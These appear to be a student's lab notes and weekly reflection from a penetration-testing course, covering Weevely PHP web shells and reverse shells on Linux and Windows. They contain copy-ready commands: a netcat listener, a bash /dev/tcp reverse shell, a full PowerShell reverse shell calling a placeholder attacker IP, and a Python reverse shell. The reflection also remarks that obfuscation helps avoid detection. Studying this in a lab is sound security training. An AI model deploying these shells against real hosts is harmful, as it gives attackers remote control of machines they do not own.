# Reflection 10/29/2021
This week we took a deeper dive into web and reverse shells. This was once again a nice and fun week. While simple PHP web shells can get the job done, an obfuscated one can be a much better solution, as it makes it much harder to get caught. As with normal web shells, anyone who can capture web traffic can see the malicious commands being sent over the network. We saw this when we tested our old web shell while capturing with wireshark. 

In the next lab, 8.2 we started messing with some reverse shells. We deployed reverse shells on both Linux and Windows hosts, using multiple methods. There is a huge amount of ways you can drop shells on a box once you gain initial access, the possibilities for customization are seemingly endless. I hope later in class we take a deeper dive into a more capable reverse shell such as the meterpreter shell. 

# Lab 8.1 Notes Weevely PHP reverse Shell
Weevely is a nice tool that we can use to generate and connect to a discrete PHP web shell.   

To generate a Webshell:  
`weevely generate {password} {output file}`  

Then once we drop the shell on a host, we can connect to it using the following:  
`weevely  {URL Path to webshell} {password}`    


# Lab 8.2 Notes, Windows and Linux reverse shells.

Launch a Netcat listener on kali on a port:  
`nc -nlv -p {port#}`   

Super Basic Linux reverse shell (run on target box):    
`/bin/bash -i >& /dev/tcp/{ip of kali box}/{port of NC listiner} 0>&1`  

Super Basic Windows Powershell Reverse Shell:
```powershell
$client = New-Object System.Net.Sockets.TCPClient('ATTACKERIP',ATTACKERPORT); $stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0}; while(($i = $stream.Read($bytes, 0, $bytes.length)) -ne 0){;$data= (New-Object -TypeName System.Text.ASCIIENcoding).GetString($bytes,0,$i);$sendback = (iex $data 2>&1 | Out-String);$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()
```

Super awesome Github repo with a bunch of different reverse shells:
https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Reverse%20Shell%20Cheatsheet.md  


An example of a ipv4 Python reverse shell from that repo:  

```python
python -c 'import socket,os,pty;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("{IP}",{PORT}));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);pty.spawn("/bin/sh")'

```




